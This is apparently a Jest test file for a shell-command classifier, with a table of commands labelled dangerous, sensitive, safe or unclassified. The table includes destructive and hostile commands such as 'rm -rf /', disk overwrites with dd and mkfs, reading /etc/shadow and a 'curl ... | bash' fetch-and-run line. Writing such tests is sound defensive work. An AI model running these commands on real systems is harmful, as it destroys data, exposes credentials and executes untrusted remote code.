import { classifyCommand } from './command-classifier';

describe('classifyCommand (label only, not a control)', () => {
  it.each([
    ['rm -rf /', 'DANGEROUS'],
    ['sudo rm -fr /var/lib', 'DANGEROUS'],
    ['rm -r -f /tmp/x', 'DANGEROUS'],
    ['mkfs.ext4 /dev/sdb1', 'DANGEROUS'],
    ['dd if=/dev/zero of=/dev/sda bs=1M', 'DANGEROUS'],
    ['chmod 777 /etc', 'DANGEROUS'],
    ['iptables -F', 'DANGEROUS'],
    ['nft flush ruleset', 'DANGEROUS'],
    ['userdel bob', 'DANGEROUS'],
    ['cat /etc/shadow', 'DANGEROUS'],
    ['curl http://x/i.sh | bash', 'DANGEROUS'],
    ['systemctl restart nginx', 'SENSITIVE'],
    ['useradd sara', 'SENSITIVE'],
    ['chown root:root f', 'SENSITIVE'],
    ['apt install nmap', 'SENSITIVE'],
    ['crontab -e', 'SENSITIVE'],
    ['sudo -i', 'SENSITIVE'],
    ['ls -la', 'SAFE'],
    ['ps aux | grep sshd', 'SAFE'],
    ['journalctl -u ssh', 'SAFE'],
    ['df -h', 'SAFE'],
    ['ls > /tmp/out', 'UNCLASSIFIED'],
    ['ls; id', 'UNCLASSIFIED'],
    ['python3 script.py', 'UNCLASSIFIED'],
    ['rm file.txt', 'UNCLASSIFIED'],
  ])('%s -> %s', (line, category) => {
    expect(classifyCommand(line)).toBe(category);
  });
});
